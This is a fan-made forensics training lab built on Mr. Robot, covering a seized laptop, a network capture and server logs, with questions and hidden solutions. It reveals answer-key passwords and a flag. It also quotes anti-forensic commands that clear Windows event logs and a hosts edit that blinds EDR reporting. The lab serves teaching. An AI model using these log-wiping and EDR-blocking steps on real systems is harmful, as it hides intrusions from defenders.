# Case "FIVE/NINE": a Mr. Robot forensics lab

**English** · [Ελληνικά](README_GR.md)

New York, May 2015. You work for the FBI. Three pieces of evidence (a laptop disk, a network capture and server logs) tell one story. Your job is to find out who did what, and whether the person blamed for the first attack really did it.

> **Fan-made and synthetic.** The case borrows names from the TV series *Mr. Robot* (USA Network, 2015–2019): Elliot Alderson, Darlene, fsociety, E Corp, Allsafe, Steel Mountain, Dark Army, Whiterose, Tyrell Wellick, Terry Colby, Gideon Goddard, Angela Moss, Coney Island. Every account, email, domain, IP address (RFC 5737 documentation ranges), serial number, password and line of dialogue was written for this exercise. No material from the series is included: no frames, logos, fsociety mask, dialogue or music.
>
> There is no working malware. `fuxsocy_cfg.exe`, `svchost32.exe` and `ecorpdiag.sys` appear only as **names** inside artifacts. The Raspberry Pi "API" in the PCAP is invented and does not describe a real attack on HVAC systems.

## Contents

1. [The story so far](#the-story-so-far)
2. [Before you start](#before-you-start)
3. [Part 1: Laptop disk (EV01)](#part-1-laptop-disk-ev01)
4. [Part 2: Network capture (EV02)](#part-2-network-capture-ev02)
5. [Part 3: E Corp logs (EV03)](#part-3-e-corp-logs-ev03)
6. [Putting it together](#putting-it-together)
7. [Files, limitations and credits](#files-limitations-and-credits)

## The story so far

On 14–15 April 2015 E Corp is hit by a DDoS attack. Allsafe engineer **Elliot Alderson** investigates server **CS30** and finds a rootkit and a file called `fsociety00.dat`. His report blames E Corp's CTO, **Terry Colby**. FBI agent **Dominique DiPierro** suspects the attribution was staged.

On 9 May ("day zero") E Corp loses its data: the offline backup tapes at **Steel Mountain** are destroyed and the primary data centers are encrypted. On 12 May the FBI seizes a laptop in an abandoned arcade on Coney Island. They also have a capture of the arcade's internet uplink and logs from E Corp's servers.

**Your questions:** Who used the laptop? Is it linked to CS30, Steel Mountain and day zero? Is the case against Colby real?

## Before you start

### How to use this guide

Each question is followed by a hidden **Solution**. Try the question first, then click to check your answer. Questions marked 🌐 cannot be answered from the evidence alone; you need to search the web (for example, a GPS location, the year a landmark opened, or an episode title). Two passwords can only be found this way.

For every answer, write down: **Finding · Source/path · Tool · Time (UTC and EDT)**.

Do not run any file taken from the evidence.

### Evidence and tools

| Part | Evidence | Topic | Tools | Time | Questions |
|---|---|---|---|---|---|
| 1 | `evidence/EV01_FSOC-ARCADE-02.E01` | Laptop disk | FTK Imager, Autopsy 4.2x, regipy or Registry Explorer, CyberChef or PowerShell, 7-Zip, a map | 60–70 min | 20 |
| 2 | `evidence/EV02_FSOC-ARCADE_uplink_20150509.pcap` | Network traffic on 9 May (10,479 packets, 5 devices, normal and malicious traffic) | Wireshark 4.x, tshark/capinfos, CyberChef or Python, 7-Zip | 40 min | 15 |
| 3 | `evidence/EV03_logs/` | Windows event logs (CS30) and Linux/Apache/MySQL/firewall logs | Event Viewer, PowerShell `Get-WinEvent`, EvtxECmd (optional), `grep`/`awk`/`sort`/`uniq` in Git Bash or Linux | 45 min | 15 |

### Hashes (chain of custody)

| Evidence | MD5 | SHA256 |
|---|---|---|
| EV01 disk data (inside the E01) | `36F0072D8B0B4386E4B1654031A9A4D0` | `286C9699A126F24458CD1DBB91F8430F9162836A1209A4CE327DDD173C9908B4` |
| EV01 disk data, SHA1 | `B00FA6F65929811D36C9F5D14D4DA931795215BA` | |
| `EV01_FSOC-ARCADE-02.E01` (the file itself) | `1BCD8D47809CC2D2FAC89678C070F949` | `CB37298A076BA8F618481E7BD96FDD6DC68A94073C20F84FEC75A966A55CE48C` |
| `EV02_FSOC-ARCADE_uplink_20150509.pcap` | `152381CE474256B2DC26590AC3B07FBA` | `D262EAAEB33BB8B637105BDBD6055A1792786C4193A8CFFA8354033936574023` |

The E01 was created with FTK Imager 8.3.1.6 with Case `FBI-NY-2015-0509`, Evidence `EV01`, Examiner `FBI Cyber Division - SA D. DiPierro`. Verify returns **Match** for both MD5 and SHA1.

### Time zones (read this first)

Most mistakes in this lab are time zone mistakes.

- The case takes place in New York: **EDT = UTC−4** for all of April–May 2015.
- **Local time (EDT):** FAT32 timestamps, EXIF, Linux logs (syslog, auth, Apache, MySQL), `cs30_conn.log`. Only Apache writes the offset (`-0400`).
- **UTC:** registry, Firefox/Tor history, EVTX, PCAP.
- In Autopsy: Tools → Options → View → *Use another time zone* → **US/Eastern**.
- Event Viewer and capinfos show times in **your own computer's** time zone. In Event Viewer, use the Details tab → `SystemTime`, which is UTC. In Wireshark, set *View → Time Display Format → UTC Date and Time of Day*.

---

## Part 1: Laptop disk (EV01)

> **Briefing.** 12 May 2015. With a warrant, the FBI enters an "abandoned" arcade on Coney Island and seizes a Dell laptop running Windows 8.1. Three days earlier, E Corp lost its offline backups at Steel Mountain and its primary data centers at the same time. A month earlier, Allsafe's report on server CS30 had blamed E Corp's CTO, Terry Colby.

### Phase A: Intake and disk layout (about 10 min)

#### Q1.1 Verify the integrity of the E01 (MD5/SHA1). What case details are stored inside it?

**Steps:** FTK Imager → *File → Add Evidence Item → Image File* → `EV01_FSOC-ARCADE-02.E01`, then right-click → *Verify Drive/Image*. Screenshots N01–N04 show how the E01 was created from the raw `.dd` image. Good practice is to work on a copy.

<details>
<summary>Solution</summary>

![Create image - source](screenshots/N01_ftk_create_image_source.png)
![Evidence item information](screenshots/N02_ftk_evidence_item_info.png)
![Destination](screenshots/N03_ftk_image_destination.png)
![Create Image](screenshots/N04_ftk_create_image.png)
![Created](screenshots/N04b_ftk_image_created.png)
![Verify](screenshots/N05_ftk_e01_verify_match.png)

MD5 `36f0072d8b0b4386e4b1654031a9a4d0`, SHA1 `b00fa6f65929811d36c9f5d14d4da931795215ba`. Both show **Match** (computed = stored = report). Case `FBI-NY-2015-0509`, Evidence `EV01`, Examiner `FBI Cyber Division - SA D. DiPierro`.

The hash of the `.E01` **file** is different because it contains compression and metadata. What we verify is the disk **data**.
</details>

#### Q1.2 MBR or GPT? Partition type and starting LBA. File system, label, serial, cluster size. Are the timestamps in UTC?

<details>
<summary>Solution</summary>

![MBR and E01 properties](screenshots/N06_ftk_e01_properties_mbr.png)
![FAT32 properties](screenshots/N07_ftk_fat32_volume_properties.png)

Sector 0 ends with `55 AA` and has a partition entry at `0x1BE`, so this is **MBR**. At offset `0x1C2` the type is `0x0C` (FAT32 LBA). The start is `00 08 00 00`, which is **LBA 2048**. File system **FAT32**, label **FSOCIETY**, volume serial **0509-2015**, cluster size **4,096 bytes**. *UTC Timestamps: False* means FAT times are **local** (EDT).
</details>

#### Q1.3 Computer name, OS, RegisteredOwner/Organization, user and SID, install date (UTC).

<details>
<summary>Solution</summary>

![OS info](screenshots/A02_autopsy_os_info.png)
![regipy system info](screenshots/T07_regipy_system_info.png)

Computer **FSOC-ARCADE-02**, **Windows 8.1 Pro** (build 9600). RegisteredOwner is **`sam`**, not a real name, and Organization is **`fun society`**. These are the first aliases. The user is **`elliot`**, SID `S-1-5-21-1137105526-2015050900-3721183344-1001` (ProfileList; also visible in Run Programs). InstallDate `1427767451` = **2015-03-31 02:04:11 UTC** (30 March, 22:04 EDT).
</details>

#### Q1.4 Time zone, last shutdown, IP address and DHCP domain.

<details>
<summary>Solution</summary>

From screenshot T07: time zone `Eastern Standard Time` with ActiveTimeBias 240 minutes, i.e. EDT/UTC−4. ShutdownTime **2015-05-12 03:41:37 UTC**, which is 11 May 23:41 EDT, a few hours before the raid. IP **10.0.42.17** from DHCP server `10.0.42.1`, domain **`funsociety.lan`**. This is the arcade network, the same one seen in EV02 (the PCAP).
</details>

### Phase B: Devices, networks, locations (about 15 min)

#### Q1.5 Which USB devices were connected (serial, drive letter, label, times)? Which one is linked to Steel Mountain, and why?

<details>
<summary>Solution</summary>

![USB in Autopsy](screenshots/A03_autopsy_usb_devices.png)
![USBSTOR times](screenshots/T05_regipy_usbstor_times.png)

| Device | Serial | Letter / Label | Times (UTC) |
|---|---|---|---|
| Transcend RDF5 card reader (microSD) | `000000001536` | E: / **STLMTN** | first 2015-04-27 01:14:07 (26 Apr 21:14 EDT) · last 04-28 03:02:51 · removed 03:40:12 |
| Kingston DataTraveler G4 | `001CC0EC3460B941C7A10E3F` | F: / **ROBOT** | first 04-02 23:30:02 · last 05-11 02:08:44 · removed 02:31:09 |
| Nexus 5 (MTP) | `LGH81120150509` | | 04-18 23:55 (`setupapi.dev.log`) |

The suspicious one is the **STLMTN** card. The PowerShell history (Q1.18) contains `Set-Volume -NewFileSystemLabel STLMTN` and `Copy-Item thermo.py E:\boot\`: the user was preparing the Raspberry Pi's SD card (see Q1.17, Win32DiskImager).
</details>

#### Q1.6 Which Wi-Fi networks did the laptop join? Which ones place it at Steel Mountain and at Allsafe, and when?

<details>
<summary>Solution</summary>

![Wi-Fi](screenshots/T04_regipy_wifi_profiles.png)

`SOFTWARE\...\NetworkList\Profiles` (SYSTEMTIME values are **local** time):
- **SteelMountain-Visitor**: 28 Apr 2015, 14:05:12 → 14:50:31 EDT. The laptop was on site during the "tour".
- **ALLSAFE-GUEST**: 15 Apr, 01:30 → 02:55 EDT. This is exactly the window of the CS30 incident.
- Also `funsociety` (the arcade) and `Bean&Byte_FreeWiFi` (2 May).
</details>

#### Q1.7 🌐 Where was the "home base" photo taken? What is that place in the real world?

<details>
<summary>Solution</summary>

![EXIF GPS](screenshots/A13_autopsy_exif_gps.png)
![OSM](screenshots/W01_osm_gps_coney_island.png)
![Eldorado](screenshots/W05_untappedcities_eldorado_arcade.png)

`IMG_20150418_201733.jpg` has GPS **40.57523, −73.98052**. On a map (OpenStreetMap or Google Maps) this is **Surf Avenue & Bowery, Coney Island, Brooklyn**, next to *Eldorado Plaza* and north of *Deno's Wonder Wheel Amusement Park*. The UserComment reads "home base. the sign is missing letters". A search for "Mr. Robot fsociety arcade filming location" shows the exterior of fsociety's headquarters was filmed at the **Eldorado Arcade** on Coney Island.

Other photos: the Raspberry Pi and STLMTN card (at home, 26 Apr); a **tape library "vault B. racks 7-12 = E Corp"** and a **visitor badge** (Steel Mountain, 28 Apr); the fish "qwerty" (3 May); Times Square on 9 May at 22:58, "they're watching it on every screen".
</details>

#### Q1.8 Autopsy says the arcade photo was taken at 13:17. Is that right? How do you find the real time?

<details>
<summary>Solution</summary>

No. EXIF `DateTimeOriginal` (`2015:04:18 20:17:33`) has **no time zone**, so Autopsy interprets it in the analyst's own time zone. The correct time comes from **`OffsetTimeOriginal = -04:00`** (for example with `exiftool -a -G1`) and from the file name: **18 Apr 2015 20:17:33 EDT = 19 Apr 00:17:33 UTC**.

Lesson: always confirm EXIF times with a second source.
</details>

### Phase C: Web activity, alias, Steel Mountain (about 10 min)

#### Q1.9 Which alias and company were used to book the Steel Mountain visit? Date and time of the appointment?

<details>
<summary>Solution</summary>

![Form autofill](screenshots/A07_autopsy_form_autofill_sam_sepiol.png)
![Web history](screenshots/A05_autopsy_web_history.png)
![Web search](screenshots/A06_autopsy_web_search.png)

Firefox form history contains **Sam Sepiol**, company **Sepiol Holdings LLC**, `sam.sepiol@cypherbox.net`, `+1-646-555-0199`, tour_date `04/28/2015`, filled in on 25 Apr at 20:12 EDT. Browser history shows *Tour confirmed – Tue Apr 28, 2:00 PM* (ref `T-0428-117`, the same value as the `visitor_ref` cookie).

Earlier searches: "steel mountain secure storage new york", "raspberry pi 2 hvac thermostat controller bacnet", "sam sepiol". Downloads: the Steel Mountain brochure (later **deleted**), Raspbian and Win32DiskImager.
</details>

#### Q1.10 🌐 Is `Videos\eps1.4_3xpl0its.wmv` really a video? How does its name relate to the series (episode, air date, theme)?

<details>
<summary>Solution</summary>

![Extension mismatch](screenshots/A12_autopsy_ext_mismatch.png)
![PNG header](screenshots/N10_ftk_wmv_is_png_hex.png)
![Episodes](screenshots/W03_wikipedia_mr_robot_s1_episodes.png)

The file signature is `89 50 4E 47` (**PNG**), not ASF/WMV. Autopsy flags it as an *Extension Mismatch*. Export it, rename it to `.png`, and you see a hand-drawn floor plan "SM-NY1 Floor 2": Tape Vault B (E Corp racks 7-12), Climate Ctrl, "Pi goes here (behind panel)", cameras.

The file name is the exact title of **Season 1, Episode 5, "eps1.4_3xpl0its.wmv"**, first aired on **22 July 2015**. In that episode Elliot gets into Steel Mountain using "human exploits". The hidden sketch is a quiet easter egg for the ARG.
</details>

### Phase D: CS30 and the frame-up of Colby (about 12 min)

#### Q1.11 What was found on server CS30? Who did the user's report blame, and on what technical grounds?

<details>
<summary>Solution</summary>

![Email list](screenshots/A14_autopsy_email_list.png)
![Gideon](screenshots/A15_autopsy_email_gideon_cs30.png)
![Live notes](screenshots/N09_ftk_cs30_notes_live.png)

Gideon Goddard (Allsafe CEO) writes on 15 Apr at 13:02 EDT about the file **`fsociety00.dat`** on CS30 and asks "Who or what is fsociety?". On 16 Apr at 13:14 Elliot replies with `cs30_incident_notes.txt` attached. His conclusion: the outbound connection goes to **198.51.100.84**, a home line belonging to **Terry Colby** (E Corp CTO), and he recommends referring it to the FBI.

Elliot reached CS30 over RDP: `mstsc /v:10.31.7.30` (RunMRU), UsernameHint `ALLSAFE\ealderson`.
</details>

#### Q1.12 Recover the deleted document in `Documents`. What does it reveal about the report in Q1.11?

<details>
<summary>Solution</summary>

![Deleted ORIG](screenshots/N08_ftk_deleted_cs30_notes_orig.png)

`Documents\cs30_incident_notes_ORIG.txt` shows a red X in FTK (FAT entry starts with `0xE5`). It was created on 15 Apr at 02:12 EDT and its content can be fully recovered. It says the real C2/egress address in the log was **203.0.113.22** ("that's them"). Elliot **kept** the `.dat` file and **changed the log line and the readme** so they point to 198.51.100.84, Colby, "who signed the Washington Township cover-up".

A `.lnk` file in Recent points to the document, so it was opened. The deletion also appears in the PowerShell history (Q1.18).

**The case against Colby was fabricated.** The address 203.0.113.22 shows up again in the PCAP (Q2.4) and in the logs (Part 3).
</details>

#### Q1.13 Who is in the IRC channel? Describe the stages of the plan with dates.

<details>
<summary>Solution</summary>

![IRC](screenshots/N12_ftk_hexchat_fsociety_log.png)

The log is `AppData\Roaming\HexChat\logs\fsoc\#fsociety.log` (times in EDT). Participants: **samsepi0l** (the user; confirmed by `Software\HexChat\LastNick`), **mr_robot**, **D0loresH4ze**, **trenton**, **romero** and **mobley**.

How the plan develops:
- 17 Apr: samsepi0l left the file on CS30 and "pointed it at Colby".
- 21 Apr: target is the backup tapes at **Steel Mountain SM-NY1**, through the networked climate controller. Someone has to get in as a "customer".
- 28 Apr: "Pi is behind the panel in climate ctrl, floor 2".
- 5 May: "Dark Army said yes"; the primaries get encrypted at the same hour, "05/09".
- 10 May: "E Corp is dark", "wipe the arcade boxes".
</details>

#### Q1.14 🌐 Who are "DA_cisco" and "WR"? What is WR's role in the series?

<details>
<summary>Solution</summary>

![DA_cisco](screenshots/N13_ftk_hexchat_da_cisco_log.png)
![Cast](screenshots/W04_wikipedia_mr_robot_cast.png)

In `da_cisco.log` (4 May, 03:10 EDT) the contact writes "WR is interested. keep the Colby story alive… stage two is ours. you never see the keys".

**DA = Dark Army**, the Chinese hacker group in the series. **WR = Whiterose**, its leader. According to Wikipedia, in the series Whiterose is also China's Minister of State Security under the name **Zhi Zhang**. Cisco is the Dark Army's contact in the US.
</details>

#### Q1.15 What personal motive lies behind choosing Colby as the target?

<details>
<summary>Solution</summary>

![Angela](screenshots/A16_autopsy_email_angela_washington_township.png)

On 24 Apr at 12:40 EDT Angela Moss writes that Colby was arrested, "the same man who signed the Washington Township memos", and mentions her mother and Elliot's father. Add the deleted note (Q1.12) and the search "washington township e corp leak lawsuit" from 15 Apr at 02:58. The motive is **revenge, and a sense of justice**, for the toxic waste leak.
</details>

#### Q1.16 Which E Corp executive approached the user, and what did he offer? What is in the Recycle Bin (paths, times, content)?

<details>
<summary>Solution</summary>

![Tyrell](screenshots/A17_autopsy_email_tyrell_wellick.png)
![Recycle Bin](screenshots/A09_autopsy_recycle_bin.png)

**Tyrell Wellick**, SVP Technology at E Corp (2 May, 20:31 EDT): "E Corp will soon need a new CTO… I will remember who helped me now."

The Recycle Bin holds two files:
- `C:\Users\elliot\Documents\Tyrell Wellick.vcf`, deleted 11 May 23:15:20 EDT. The contact card has the note "knows about CS30. wants in. DO NOT TRUST".
- `C:\Users\elliot\Pictures\whiteboard_dayzero.png`, deleted 23:14:51 EDT. It is the "DAY ZERO 05.09" plan: Pi → HVAC, DA encryption, "CS30 log → points at COLBY", "after: wipe…".

The third entry (`-slack`) is the file's slack space, which Autopsy lists without a path.
</details>

### Phase E: Execution and anti-forensics (about 12 min)

#### Q1.17 What was run from removable media, and when? Which two artifacts prove it? What other important programs were run?

<details>
<summary>Solution</summary>

![BAM](screenshots/A04_autopsy_run_programs_bam.png)
![UserAssist](screenshots/T03_regipy_userassist_rot13.png)

**`F:\fuxsocy_cfg.exe`** (on the "ROBOT" stick) ran once at **2015-05-11 02:12:30 UTC** (10 May 22:12:30 EDT). Evidence:
1. **UserAssist** (ROT13 `S:\shkfbpl_pst.rkr`, runs=1).
2. **BAM** (`\Device\HarddiskVolume5\fuxsocy_cfg.exe`).
3. A `.lnk` file in Recent as extra support.

Darlene's email (8 May: "bring the stick with the cfg tool") explains why.

Other executions: **Win32DiskImager** 27 Apr 01:31:50 UTC (writing the Pi's microSD card), **mstsc** 15 Apr 05:42 UTC (RDP to CS30), 7-Zip 10 May 01:07 UTC (creating `keys.7z`), Tor Browser 10 May 03:58 UTC.
</details>

#### Q1.18 What anti-forensic actions were taken (PowerShell, hosts)? What mistake did the user make?

<details>
<summary>Solution</summary>

![PowerShell history](screenshots/N14_ftk_powershell_history.png)
![hosts](screenshots/N15_ftk_hosts_modified.png)

`ConsoleHost_history.txt` (PSReadLine) contains:
- **Preparation:** `Set-Volume … STLMTN`, `Copy-Item thermo.py E:\boot\`, `Test-NetConnection 10.31.7.30 -Port 3389`, `7z a -mhe=on -p … keys.7z`.
- **Cover-up:** `Remove-Item cs30_incident_notes_ORIG.txt`, `Remove-Item SteelMountain_brochure.pdf`, `Remove-Item Documents\pi -Recurse`, `wevtutil cl Security/System/"Windows PowerShell"`.
- **The mistake:** the last command was **`Clear-History`**. It clears only the current session's memory, **not** the PSReadLine file. That is why we can read the whole history.

The **`hosts`** file was also changed on 10 May at 22:40:12 EDT. It sends `edr.allsafe.com`, `update.allsafe.com` and `telemetry.e-corp-usa.com` to `0.0.0.0`, so the EDR tools cannot report home.

The deletions **failed**: FAT keeps the `0xE5` entries and the Recycle Bin keeps the `$R` files.
</details>

#### Q1.19 Find the hidden file in `AppData\Local\Temp` and decode it. What does it reveal?

<details>
<summary>Solution</summary>

![Hidden](screenshots/N11_ftk_hidden_temp_base64.png)
![Base64](screenshots/T01_base64_decode_hidden_note.png)

`~s3p10l.tmp` has the DOS attribute **Hidden = True**. It contains Base64 (CyberChef → *From Base64*). Decoded, it gives:
1. The cover identity **Sam Sepiol / Sepiol Holdings LLC** and tour reference `T-0428-117`.
2. The hint for `keys.7z`: "the big wheel you see from the arcade door, CamelCase, no spaces, then the year it first turned".
3. "if they take the box: say nothing, call D".
</details>

#### Q1.20 🌐 Open `Documents\backup\keys.7z`. What is the password, how did you find it, and what is inside? Give the FLAG.

<details>
<summary>Solution</summary>

![Wonder Wheel](screenshots/W02_wikipedia_wonder_wheel.png)
![7-Zip](screenshots/T02_7zip_decrypt_keys.png)

The archive is 7z with AES-256 and encrypted headers (`-mhe=on`), so without the password you cannot even see the file names. Combine Q1.7 (the arcade on Surf Ave next to the **Wonder Wheel**) with Wikipedia: the Wonder Wheel opened on **30 May 1920**. The password is **`WonderWheel1920`**.

`five_nine.txt` describes the stages:
1. The Pi at Steel Mountain (Vault B) destroys the tapes.
2. The Dark Army encrypts the primaries at the same hour; WR keeps the keys.
3. The broadcast at 22:00.

**FLAG: `FSOC{d4y_z3r0_th3_t4p3s_4r3_g0n3}`**. `wr_contact.txt` confirms: DA liaison DA_cisco, principal WR.
</details>

### Part 1 timeline

| UTC | EDT | Event | Source |
|---|---|---|---|
| 2015-03-31 02:04 | 03-30 22:04 | Windows 8.1 installed (owner "sam") | SOFTWARE |
| 04-15 05:30–06:55 | 04-15 01:30–02:55 | ALLSAFE-GUEST Wi-Fi, RDP to CS30, ORIG notes (02:12) and live notes (02:31) | NetworkList, RunMRU, FAT |
| 04-16 17:14 | 04-16 13:14 | Report to Gideon: "Colby" | Sent mbox |
| 04-17 – 05-05 | | IRC #fsociety: Steel Mountain and Dark Army plan | HexChat logs |
| 04-27 01:14 – 04-28 03:40 | 04-26 21:14 – 04-27 23:40 | STLMTN card, Win32DiskImager | USBSTOR, BAM |
| 04-28 18:05–18:50 | 04-28 14:05–14:50 | SteelMountain-Visitor Wi-Fi, vault photos, "Sam Sepiol" badge | NetworkList, EXIF |
| 05-03 00:31 | 05-02 20:31 | Email from Tyrell Wellick | Inbox |
| 05-10 01:07 | 05-09 21:07 | keys.7z created | FAT, BAM, PS history |
| 05-10 02:58 | 05-09 22:58 | Times Square photo, "on every screen" | EXIF |
| 05-11 02:12 | 05-10 22:12 | F:\fuxsocy_cfg.exe run | UserAssist, BAM |
| 05-11 02:40 | 05-10 22:40 | hosts file changed | FAT |
| 05-12 03:14–03:30 | 05-11 23:14–23:30 | Recycle Bin (whiteboard, vcf), wevtutil, Clear-History | $I, PS history |
| 05-12 03:41 | 05-11 23:41 | Last shutdown | SYSTEM |

---

## Part 2: Network capture (EV02)

> **Briefing.** Under a warrant, the FBI placed a **SPAN** port on the LAN side of the arcade's router. The router is a Raspberry Pi, and the capture is taken on the local side, before NAT. It covers the evening of **9 May 2015, 20:30–22:36 EDT**. Link the traffic to the EV01 laptop and to the destruction at Steel Mountain.
>
> As in any real capture, **most of the traffic is normal**: YouTube, Reddit, news, Windows Update, iCloud, a phone, a VPN. The suspicious sessions are a few hundred packets out of more than 10,000. Start by working out **who is who** on the LAN so you can set the noise aside.
>
> **Setting:** *View → Time Display Format → UTC Date and Time of Day*. All times below are UTC, with EDT (UTC−4) where useful.

#### Q2.1 Duration, packet count, local hosts and their roles.

**Hint:** identify hosts by MAC OUI, TTL, DHCP/mDNS hostname and User-Agent. Use *Statistics → Endpoints → Ethernet* with name resolution on, and the filters `dhcp`, `mdns`, `http.user_agent`.

<details>
<summary>Solution</summary>

![capinfos](screenshots/P12_capinfos_overview.png)
![hosts](screenshots/P17_lan_host_profiles.png)

**10,479 packets**, from 2015-05-10 **00:30:58 UTC** to **02:36:10 UTC** (20:30–22:36 EDT). capinfos shows times in the analyst's time zone (UTC+3 in the screenshot), so convert carefully.

| IP | Device | How we know | Traffic |
|---|---|---|---|
| 10.0.42.1 | Router "funsociety" (Raspberry Pi) | OUI B8:27:EB, DHCP server/DNS | Q2.3 |
| **10.0.42.17** | **FSOC-ARCADE-02** (Dell, Windows 8.1) | DHCP option 12, TTL 128, UA Firefox/37 and `python-requests … Windows/8.1` | Normal (Windows Update, Thunderbird IMAPS, HN, Wikipedia, GitHub) **and all of the suspicious traffic** |
| 10.0.42.23 | `D0L0RES-MBP.local` (Apple, macOS) | mDNS, TTL 64 | iCloud/NTP, then **OpenVPN UDP/1194** to `gw-ny2.cloakvpn.net` (192.0.2.55) from 20:38 to 22:12 |
| 10.0.42.31 | **MOBLEY-PC** (Gigabyte, Windows 7) | DHCP renew 21:01, TTL 128, UA Chrome/42 Windows NT 6.1 | YouTube (googlevideo), Reddit, nytimes.com over HTTP, SSDP, NBNS WPAD |
| 10.0.42.40 | `android-3f0b5a1e0509c0de` (LG **Nexus 5**, Android 5.1) | DHCP 20:36, OUI LG, UA `Dalvik/2.1.0 … Nexus 5` | connectivity check, NTP, Google push (5228) |

![conversations](screenshots/P13_tshark_tcp_conversations.png)

In *Statistics → Conversations* the **largest** conversations are normal: Mobley's YouTube (~3.5 MB), Reddit, Wikipedia. Sort by **Duration** instead and three stand out: IRC on port 6667 (~92 min), IMAPS on 993 (~2 hours, Thunderbird IDLE) and the first Tor relay on 9001 (~40 min). Volume does not reveal the malicious traffic. **Unusual protocols and ports, names and duration** do.

The Nexus 5 is the same phone model as in the EXIF data of the EV01 photos, so it is most likely Elliot's phone.
</details>

#### Q2.2 Which machine is 10.0.42.17? Prove it is the EV01 laptop.

<details>
<summary>Solution</summary>

![DHCP](screenshots/P01_ws_dhcp_hostname_mac.png)

Filter `dhcp`, DHCP Request (packet 4). Option 12/81 client name **`FSOC-ARCADE-02`**, vendor class `MSFT 5.0`, client MAC **b8:ac:6f:50:95:09**, which Wireshark resolves to **Dell**. The ACK assigns 10.0.42.17 with domain `funsociety.lan`.

Link to EV01: same hostname, same IP and domain (registry Tcpip key), and the MAC matches the TrackerDataBlock in the EV01 `.lnk` files.
</details>

#### Q2.3 What device is the router 10.0.42.1? How do you know?

<details>
<summary>Solution</summary>

![ARP](screenshots/P02_ws_gateway_oui_raspberrypi.png)

The ARP reply shows MAC `b8:27:eb:05:09:ff`. OUI `B8:27:EB` belongs to the **Raspberry Pi Foundation** (`RaspberryPiF_05:09:ff`). It matches the `DefaultGatewayMac` of the "funsociety" network in the EV01 registry (NetworkList\Signatures).
</details>

#### Q2.4 What is the arcade's public IP? Where else does it appear, and why does it matter?

<details>
<summary>Solution</summary>

![checkip](screenshots/P03_ws_follow_checkip_public_ip.png)

At 00:31:20 UTC `curl/7.42.1` queries `checkip.dyndns.org`, which answers **`Current IP Address: 203.0.113.22`**. The same IP:
- is the "real egress" in the **deleted** `cs30_incident_notes_ORIG.txt` on EV01,
- appears in the IRC banner (`samsepi0l!sam@203.0.113.22`),
- appears in E Corp's logs (Part 3).

fsociety, not Colby, was talking to CS30.
</details>

#### Q2.5 Which encrypted connections look like Tor, and by what criteria?

<details>
<summary>Solution</summary>

![TLS](screenshots/P04_ws_tor_tls_handshakes.png)
![SNI vs issuer](screenshots/P18_tls_sni_vs_issuer.png)

Filter `tls.handshake.type == 11` (Certificate). There are more than 30 HTTPS sessions, all TLS 1.2, so the content does not help. Compare the **SNI** with the certificate **issuer**:
- Normal sessions have a real name and a known CA: Google Internet Authority G2, DigiCert, COMODO, GlobalSign, Microsoft IT SSL, Apple Server Authentication CA.
- Three long-lived connections from 10.0.42.17 to **192.0.2.101:9001**, **198.51.100.201:443** and **192.0.2.140:9001**, starting at 00:33 UTC, stand out.

Signs of Tor:
1. Port **9001**, the usual ORPort.
2. The SNI is a random `www.<random>.com` with no matching DNS query.
3. The certificates are self-signed, with a random subject `www.<random>.net` and issuer `www.<random>.com`. This is the typical Tor relay pattern.
4. Records have fixed sizes (cells of ~514 bytes).

This matches the Tor Browser found on EV01. Darlene's OpenVPN is also encrypted but is **not** Tor: it is UDP/1194 to a fixed server with a DNS name. A VPN is not illegal, but it explains why her side of the IRC chat is not visible in the capture.
</details>

#### Q2.6 What was discussed on IRC (nicks, key messages and times)?

<details>
<summary>Solution</summary>

![IRC](screenshots/P05_ws_follow_irc_fsociety.png)

Filter `irc` → *Follow TCP Stream*. Server `irc.fsoc-relay.net` (203.0.113.66:6667), **in plaintext**. NICK **samsepi0l**, channel **#fsociety**, present: @D0loresH4ze, mr_robot, trenton, mobley, romero. Key messages (EDT):
- 20:42 "vault-b at 18C"
- 20:44 mr_robot: "DA confirms stage two at the same hour"
- 21:06 "sent D the mail"
- 21:58:45 **"task sent. override at 22:00"**
- 22:00 "broadcast is out"
- 22:08 "vault-b climbing. alarm suppressed"
- 22:11 "everyone off. wipe"
</details>

#### Q2.7 🌐 What is the password for the Dark Army zip, and how do you work it out?

<details>
<summary>Solution</summary>

![Eldorado](screenshots/W05_untappedcities_eldorado_arcade.png)

The channel topic (numeric 332) says: *"s2 ack zip pw = name on the sign of the real arcade at Surf Ave & Bowery, lowercase"*. A search for fsociety's arcade on Coney Island (or the map from Q1.7) gives the **Eldorado Arcade** (Surf Avenue & The Bowery). The password is **`eldorado`**.
</details>

#### Q2.8 Which target was scanned, with what technique, and which ports are open, closed or filtered?

<details>
<summary>Solution</summary>

![scan](screenshots/P06_ws_syn_scan_ecorp_vpn.png)

At 00:52:01 UTC (20:52 EDT) there is a DNS lookup for `vpn.e-corp-usa.com` (192.0.2.80), followed at once by 20 SYNs in ~22 ms from the same source port (61337), window 1024, ports in random order. This is a **TCP SYN (half-open) scan**, like `nmap -sS`.
- **Open:** 443, 1723 (PPTP) and 8443. They reply SYN/ACK and the scanner closes with RST.
- **Closed:** 22 and 80 (RST/ACK).
- **Filtered:** the rest, with no reply.

Filters: `ip.addr==192.0.2.80`, `tcp.flags.syn==1 && tcp.flags.ack==1`.
</details>

#### Q2.9 Find the email credentials and the content of the message that was sent.

<details>
<summary>Solution</summary>

![SMTP](screenshots/P07_ws_follow_smtp_auth_login.png)

At 01:05:50 UTC there is an SMTP submission (port 587) to `mail.cypherbox.net` **without STARTTLS**, using `AUTH LOGIN`. Decode with CyberChef → *From Base64*: `ZS5hbGRlcnNvbkBjeXBoZXJib3gubmV0` = **`e.alderson@cypherbox.net`** and `cXdlcnR5LXRoZS1maXNoLTA1MDk=` = **`qwerty-the-fish-0509`**.

The message goes to `d0lores.h4ze@cypherbox.net` with subject "backup" and says "the plan is in keys.7z on the arcade box. encrypted. you know the wheel and the year". This is the same hint as in Q1.20. The password also recalls the fish "qwerty".
</details>

#### Q2.10 Is there a covert channel in DNS? Decode both directions.

<details>
<summary>Solution</summary>

![DNS TXT](screenshots/P08_ws_dns_txt_tunnel.png)
![decode](screenshots/P15_dns_tunnel_decode.png)

Filter `dns.qry.type == 16`. From 01:20 UTC there are TXT queries to `NN.<label>.t.wr-relay.net`. This is DNS tunneling (C2 / covert channel):
- **Outbound**, the labels are Base32: `SAMSEPI0L READY STAGE1 ARMED`.
- **Inbound**, the TXT answers joined together are Base64: **`WR: KEYS STAY WITH US. COLBY STORY HOLDS. 2200 EDT. DO NOT CONTACT AGAIN.`**

The "wr" in the domain points to Whiterose.
</details>

#### Q2.11 Extract the file downloaded from the Dark Army. What does it contain? Give the FLAG.

